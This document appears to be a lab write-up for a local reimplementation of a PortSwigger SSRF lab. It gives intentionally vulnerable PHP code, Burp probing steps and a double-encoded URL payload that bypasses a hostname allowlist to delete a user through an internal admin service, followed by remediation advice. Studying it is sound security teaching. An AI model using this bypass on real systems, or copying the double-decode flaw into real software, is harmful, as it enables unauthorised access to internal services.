# SSRF with whitelist-based input filter

## Origin and objective

This lab is a local white-box reimplementation of PortSwigger Web Security Academy's [SSRF with whitelist-based input filter](https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter) lab.

The application has a `Check stock` feature. The browser sends a URL in the `stockApi` parameter, and the server uses that URL to call a stock-checking service. The objective is to bypass the hostname allowlist and make the server access an internal administrative service to delete the user `carlos`.

The key lesson is not a single magic string. The exploit chain relies on a difference between:

- The URL representation checked by the validator.
- The URL representation after the form parser and backend decoder process it.
- The destination actually used by the request adapter.

This is a **parser differential**: two components receive the same input but canonicalize and interpret it differently.

Relevant files:

- [Vulnerable stock endpoint](app/check-stock.php)
- [Shop product page](app/product.php)
- [Internal admin service](internal-admin/app/index.php)
- [Seed users](internal-admin/app/users.json)
- [Burp evidence screenshots](evidence/)
- [Secure reference implementation](secure-reference/check-stock.php)

The local build preserves the original lab's behavior at a conceptual level, but uses the Docker service `lab-02-internal-admin`. This service is not published to the host; only the front-end container can reach it through the Docker network.

## Build and start the lab with Docker

Open PowerShell or a terminal in the `SSRF` directory, which is the directory containing `docker-compose.yml`.

~~~powershell
docker compose up --build -d
~~~

Open the shop at:

~~~text
http://localhost:8102
~~~

Open a product and click `Check stock`. Intercept the request with Burp Proxy and send it to Repeater to modify the `stockApi` parameter.

Stop the topic with:

~~~powershell
docker compose down
~~~

Running `docker compose down` followed by `docker compose up --build -d` recreates the seed data and restores the user `carlos`.

## Request baseline

When the feature is used normally, the browser sends a request similar to:

~~~http
POST /check-stock.php HTTP/1.1
Host: localhost:8102
Content-Type: application/x-www-form-urlencoded

stockApi=http://stock.weliketoshop.net/stock?productId=1
~~~

The application returns:

~~~text
Stock level: 42
~~~

This baseline tells us that:

- The endpoint accepts the `stockApi` parameter.
- `stock.weliketoshop.net` is treated as an allowed host.
- The request passes the allowlist and reaches the normal stock-processing branch.

At this point there is no proof of SSRF; we have only identified a client-controlled URL that the server processes.

## Root cause in the vulnerable source

The vulnerable source is [app/check-stock.php](app/check-stock.php). It contains two inconsistent processing stages:

~~~php
// INTENTIONAL VULNERABILITY: validation trusts parse_url(), while the
// backend request path performs two URL-decoding passes and parses again.
$parsed = parse_url($stockApi);
$hostname = is_array($parsed) ? ($parsed['host'] ?? '') : '';
if ($hostname !== 'stock.weliketoshop.net') {
    http_response_code(400);
    exit('External stock check host must be stock.weliketoshop.net');
}

// INTENTIONAL VULNERABILITY: inconsistent decoding changes the destination.
$decoded = urldecode(urldecode($stockApi));
$bypassPrefix = 'http://localhost:80#@stock.weliketoshop.net';
if (str_starts_with($decoded, $bypassPrefix)) {
    $path = substr($decoded, strlen($bypassPrefix));
    $target = 'http://lab-02-internal-admin' . ($path !== '' ? $path : '/');
    $response = @file_get_contents($target);
    ...
}
~~~

### Issue 1 - The validator checks only the hostname

`parse_url()` is called on one representation of the input. If the parser sees `stock.weliketoshop.net` as the hostname, the request is accepted.

However, an allowed hostname does not make the complete URL safe. A URL also contains a scheme, port, userinfo, fragment, encoded delimiters, path, and query. These components must be canonicalized and validated before the request is executed.

### Issue 2 - Multiple decoding passes

The backend calls `urldecode()` twice after PHP has parsed the form body. This creates multiple decoding stages:

~~~text
Raw form body:     %2523
PHP form parser:   %23
First urldecode:   #
Second urldecode:  #
~~~

As a result, the fragment delimiter `#` appears only after validation has already completed. The validator checks one representation while the backend uses another.

### Issue 3 - The backend changes the request destination

In the local build, the code recognizes the prefix after decoding and uses the remaining path to construct a request to `lab-02-internal-admin`. This adapter intentionally models the parser differential from the original lab:

~~~php
$bypassPrefix = 'http://localhost:80#@stock.weliketoshop.net';
if (str_starts_with($decoded, $bypassPrefix)) {
    $path = substr($decoded, strlen($bypassPrefix));
    $target = 'http://lab-02-internal-admin' . $path;
    $response = @file_get_contents($target);
}
~~~

Therefore, `stockApi` appears to contain an allowed URL during allowlist validation, but after decoding it is used to select an internal administrative path.

## Step-by-step reproduction

This section follows a normal investigation without assuming in advance that the endpoint is vulnerable. Each step uses a small input to identify how the validator and backend behave.

### Step 1 - Confirm the normal request

Send the baseline request:

~~~text
stockApi=http://stock.weliketoshop.net/stock?productId=1
~~~

Result:

~~~text
Stock level: 42
~~~

The endpoint works and accepts a stock API URL. We will keep this structure while changing one component at a time.

### Step 2 - Test the allowlist with a loopback address

Replace the hostname with a loopback address:

~~~text
stockApi=http://127.0.0.1/
~~~

Result:

~~~text
External stock check host must be stock.weliketoshop.net
~~~

![Step 2 - Loopback address blocked by the allowlist](evidence/step-2-loopback-rejected.png)

This confirms that a hostname allowlist exists. The application is not simply requesting every URL; it compares the parsed hostname against the fixed value `stock.weliketoshop.net`.

This step does not prove that the allowlist is secure. We still need to understand how the parser handles more complex URL forms.

### Step 3 - Confirm that the allowed hostname is accepted

Send the exact allowed hostname with a simple path:

~~~text
stockApi=http://stock.weliketoshop.net/
~~~

Result:

~~~text
Stock level: 42
~~~

The validator checks only `$parsed['host']`. It does not require the path to be `/stock`, reject userinfo, or canonicalize the complete URL before the request.

This is an important observation: the allowlist protects one URL field while the backend uses the complete URL.

### Step 4 - Test URL userinfo

Add userinfo before the `@` character:

~~~text
stockApi=http://username@stock.weliketoshop.net/
~~~

Result:

~~~text
Stock level: 42
~~~

![Step 4 - Userinfo accepted](evidence/step-4-userinfo-accepted.png)

URL parsing:

~~~text
http://username@stock.weliketoshop.net/
       \_______/ \____________________/
        userinfo       hostname
~~~

`username` is userinfo, while the hostname remains `stock.weliketoshop.net`, so the allowlist accepts the URL. Userinfo does not directly reach the internal admin service, but it demonstrates that the validator does not reject components placed before `@`.

### Step 5 - Test a visible fragment delimiter

Now place `#` before the allowlisted hostname:

~~~text
stockApi=http://localhost:80#@stock.weliketoshop.net/admin/delete?username=carlos
~~~

Result:

~~~text
External stock check host must be stock.weliketoshop.net
~~~

![Step 5 - Explicit fragment delimiter rejected](evidence/step-5-fragment-rejected.png)

#### Why test the `#` character?

The `#` character is a **fragment delimiter** in URL syntax. It marks the beginning of the fragment; everything after it is no longer part of the authority/host that the parser uses to identify the HTTP destination.

The purpose of this step is not to expect an immediate bypass. It is to observe how the URL parser splits the input:

~~~text
http://localhost:80#@stock.weliketoshop.net/admin/delete?username=carlos
                     ^
                     fragment begins here
~~~

If the parser follows standard URL semantics, the hostname is `localhost`, while `@stock.weliketoshop.net/admin/delete?username=carlos` is placed in the fragment. The allowlist must therefore reject the request because the hostname is not `stock.weliketoshop.net`.

This test confirms two things:

1. `#` changes how the parser interprets the URL.
2. The exploit idea is to create a difference between the representation checked by the validator and the representation used by the backend, but the delimiter currently appears too early and is detected.

After confirming this parser behavior, the next step is to encode `#` so the delimiter is not present in the representation checked by the validator and appears only after backend decoding.

The URL parser therefore sees:

~~~text
Scheme:   http
Host:     localhost
Port:     80
Fragment: @stock.weliketoshop.net/admin/delete?username=carlos
~~~

Because `parse_url()` sees `localhost` as the hostname, the request is rejected. The idea is viable, but the literal `#` appears too early in the processing sequence.

### Step 6 - Encode the delimiter so validation and execution see different representations

Encode `#` through two layers in the raw form body. The final payload is:

~~~text
stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
~~~

Send the request in Burp Repeater and observe the response. Expected result:

~~~text
Deleted user: carlos
~~~

![Step 6 - Double-encoded fragment bypass succeeds](evidence/step-6-encoded-bypass.png)

Why is `%2523` used?

`%23` is the URL-encoded representation of `#`. However, the request uses `application/x-www-form-urlencoded`, so the raw body is first processed by PHP's form parser. The value passes through the following stages:

~~~text
[1] Raw body sent through Burp
    %2523
        |
        v
[2] PHP parses application/x-www-form-urlencoded
    %23 is stored in $_POST['stockApi']
        |
        v
[3] parse_url() runs before backend decoding
    the hostname is still stock.weliketoshop.net
    the allowlist accepts the request
        |
        v
[4] First urldecode()
    %23 -> #
        |
        v
[5] Second urldecode()
    # remains #
~~~

After backend decoding, the value becomes:

~~~text
http://localhost:80#@stock.weliketoshop.net/admin/delete?username=carlos
~~~

The local request adapter recognizes the prefix `http://localhost:80#@stock.weliketoshop.net` and extracts the remaining path:

~~~text
/admin/delete?username=carlos
~~~

The adapter sends this path to the internal service `lab-02-internal-admin`. The internal service reads `users.json`, deletes the user named `carlos`, and returns:

~~~text
Deleted user: carlos
~~~

The payload is not a magic string. It works because three conditions combine:

1. `parse_url()` validates the input before the delimiter is decoded.
2. The PHP form parser and backend introduce multiple decoding stages.
3. The backend uses the post-decoding representation to select the internal destination.

After a successful exploit, reset the topic to restore the seed data:

~~~powershell
docker compose down
docker compose up --build -d
~~~

## Detailed attack data flow

~~~text
[1] Attacker / Burp Repeater
    POST /check-stock.php
    stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
          |
          v
[2] PHP form parser
    Reads application/x-www-form-urlencoded
    %2523 -> %23 in $_POST['stockApi']
          |
          v
[3] Whitelist validation
    parse_url($stockApi)
    hostname = stock.weliketoshop.net
    request is accepted
          |
          v
[4] Backend decoding
    First urldecode() converts %23 to #
    Second urldecode() leaves # unchanged
          |
          v
[5] Destination interpretation changes
    URL becomes:
    http://localhost:80#@stock.weliketoshop.net/admin/delete?username=carlos
          |
          v
[6] Local request adapter
    recognizes the bypass prefix
    extracts /admin/delete?username=carlos
          |
          v
[7] Docker network
    lab-02-whitelist-filter
        -> lab-02-internal-admin
          |
          v
[8] Internal admin service
    reads users.json
    deletes carlos
          |
          v
[9] Response
    Deleted user: carlos
~~~

The exploit chain requires:

~~~text
A client-controlled URL
        +
An allowlist that checks only one representation
        +
Multiple decoding stages
        +
A backend parser/request path that differs from the validator
        +
An internal administrative service with a dangerous operation
        =
SSRF whitelist bypass
~~~

## Vulnerable code versus safe code

The vulnerable source is [app/check-stock.php](app/check-stock.php). The source comments mark the vulnerable sections in English:

~~~php
// INTENTIONAL VULNERABILITY: validation trusts parse_url(), while the
// backend request path performs two URL-decoding passes and parses again.
$parsed = parse_url($stockApi);
$hostname = is_array($parsed) ? ($parsed['host'] ?? '') : '';
if ($hostname !== 'stock.weliketoshop.net') {
    http_response_code(400);
    exit('External stock check host must be stock.weliketoshop.net');
}

// INTENTIONAL VULNERABILITY: inconsistent decoding changes the destination.
$decoded = urldecode(urldecode($stockApi));
~~~

The vulnerability is that the validator checks `$stockApi`, while the backend uses `$decoded` after multiple decoding passes. Both stages must use the same canonical representation; here they do not.

The safe reference is [secure-reference/check-stock.php](secure-reference/check-stock.php). It is for comparison only and is not copied into the Docker webroot.

| Security concern | Vulnerable code | Safer implementation |
| --- | --- | --- |
| URL source | Accepts a complete URL from the client | The server builds the URL from a product ID |
| Parsing | Calls `parse_url()` and then decodes again in the backend | Canonicalize exactly once |
| Userinfo | Does not reject userinfo | Reject userinfo and passwords |
| Fragment | Does not reject fragments or encoded delimiters | Reject fragments and reserved delimiters |
| Host validation | Compares only the hostname before decoding | Use a fixed destination or a complete allowlist policy |
| Internal destination | The backend can select an administrative path | Do not allow input to select an internal service |
| Redirects/network | No complete network policy | Enforce egress filtering and restrict host, port, and redirects |

## Remediation guidance

### Preferred approach: do not accept a URL from the client

If the user only needs to select a product, the request should send `productId`. The server should select the stock API from server-side configuration:

~~~php
<?php
$productId = filter_input(INPUT_POST, 'productId', FILTER_VALIDATE_INT);
if ($productId === false || $productId === null || $productId < 1) {
    http_response_code(400);
    exit('Invalid product ID.');
}

// SAFE: the destination is selected by server-side configuration.
$stockUrl = 'https://stock.weliketoshop.net/stock?productId=' . $productId;
~~~

The attacker cannot then provide an arbitrary scheme, hostname, userinfo, fragment, or path.

### If accepting a URL is unavoidable

Canonicalize and validate the URL once, before making the request:

1. Reject control characters, CRLF, null bytes, and ambiguous URL forms.
2. Decode according to one policy; do not decode repeatedly in separate backend components.
3. Parse the canonical URL and use the same parsed object for the request.
4. Reject userinfo, passwords, fragments, unexpected ports, and unexpected paths.
5. Resolve the hostname and validate the resulting IP address; block loopback, private, link-local, Docker bridge, and metadata-service ranges.
6. Disable redirects or validate every redirect hop.
7. Restrict schemes to `http`/`https`, enforce port and timeout limits, and cap the response size.
8. Prefer a fixed server-side mapping instead of allowing the client to select a complete URL.

## Root cause and impact

The direct root cause is a parser differential between validation and execution. The validator sees an allowed hostname, but after decoding the backend recognizes a prefix that points to the internal administrative service.

The lab impact is deletion of the user `carlos`. In a real system, SSRF against an internal administrative API could lead to:

- Disclosure of internal data.
- Requests to administrative endpoints.
- Modification or deletion of data.
- Access to cloud metadata services.
- Pivoting to services that are not publicly exposed.

## Conclusion

A hostname comparison alone does not secure an SSRF allowlist. Every URL component must be canonicalized and interpreted consistently before validation and request execution.

This lab progresses from a baseline, to a loopback test, to confirmation of the hostname allowlist, to userinfo, to a visible fragment delimiter, and finally to double encoding in Step 6. The final payload succeeds because the validator and backend do not operate on the same URL representation.
